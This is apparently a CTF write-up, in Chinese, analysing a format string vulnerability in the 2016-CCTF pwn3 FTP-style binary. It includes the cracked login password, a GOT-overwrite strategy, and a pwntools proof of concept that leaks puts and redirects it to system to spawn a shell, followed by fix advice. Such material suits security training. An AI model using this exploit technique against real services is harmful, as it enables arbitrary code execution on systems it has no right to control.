# 2016-CCTF-pwn3 格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | pwn3 |
| 架构 | i386 (32位) |
| 漏洞类型 | 格式化字符串漏洞 + GOT劫持 |
| 安全保护 | Partial RELRO, No Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 中等 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序模拟一个FTP服务器，用户可以通过put命令上传文件，get命令获取文件。在get功能中，文件内容被直接传递给`printf`函数，导致格式化字符串漏洞。

### 2.2 漏洞位置

```c
// 伪代码
void get_file(char *filename) {
    char *content = get_file_content(filename);
    printf(content);  // 漏洞点: 文件内容直接作为格式字符串
}
```

### 2.3 漏洞成因

程序未对文件内容进行过滤，直接将其作为`printf`的格式字符串参数，导致格式化字符串漏洞。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Partial | GOT表可写，可劫持函数 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

由于Partial RELRO，可以修改GOT表实现函数劫持。

## 4. 漏洞利用分析

### 4.1 密码绕过

程序使用简单的密码验证，密码为`rxraclhm`(sysbdmin每个字符ASCII码减1)。

```python
original = 'sysbdmin'
password = ''
for char in original:
    password += chr(ord(char) - 1)
# password = 'rxraclhm'
```

### 4.2 利用策略

1. **绕过密码验证**: 使用破解的密码登录
2. **泄露puts地址**: 使用`%8$s`泄露puts@got地址
3. **确定libc版本**: 使用LibcSearcher确定libc版本
4. **修改GOT表**: 将puts@got修改为system地址
5. **触发利用**: 上传文件名为`/bin/sh;`的文件，调用dir命令触发system

### 4.3 关键偏移

| 偏移 | 内容 | 用途 |
|------|------|------|
| 7 | 格式化字符串 | 构造payload |
| puts@got | puts函数地址 | 泄露libc地址 |

### 4.4 GOT劫持流程

```
1. 上传文件: put('/bin/sh;', fmtstr_payload)
2. 泄露地址: get('1111') -> puts地址
3. 修改GOT: puts@got -> system
4. 触发利用: dir命令 -> system('/bin/sh;')
```

## 5. 漏洞验证

### 5.1 PoC

```python
# 泄露puts地址
puts_got = pwn3.got['puts']
put('1111', '%8$s' + p32(puts_got))
puts_addr = u32(get('1111')[:4])

# 修改GOT
payload = fmtstr_payload(7, {puts_got: system_addr})
put('/bin/sh;', payload)

# 触发
get('/bin/sh;')
show_dir()
```

### 5.2 预期结果

成功获取shell，可以执行任意命令。

## 6. 影响范围

- 可以泄露任意内存地址内容
- 可以修改GOT表实现函数劫持
- 可以执行任意代码，获取系统控制权

## 7. 修复建议

### 7.1 代码修复

```c
// 修复前
printf(content);

// 修复后
printf("%s", content);
```

### 7.2 编译选项

```bash
# 启用Full RELRO
gcc -Wl,-z,relro,-z,now -o pwn3 pwn3.c
```

### 7.3 密码安全

使用更安全的密码验证机制，避免硬编码密码。

## 8. 参考资料

- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
- [Format String Attack - OWASP](https://owasp.org/www-community/attacks/Format_string_attack)
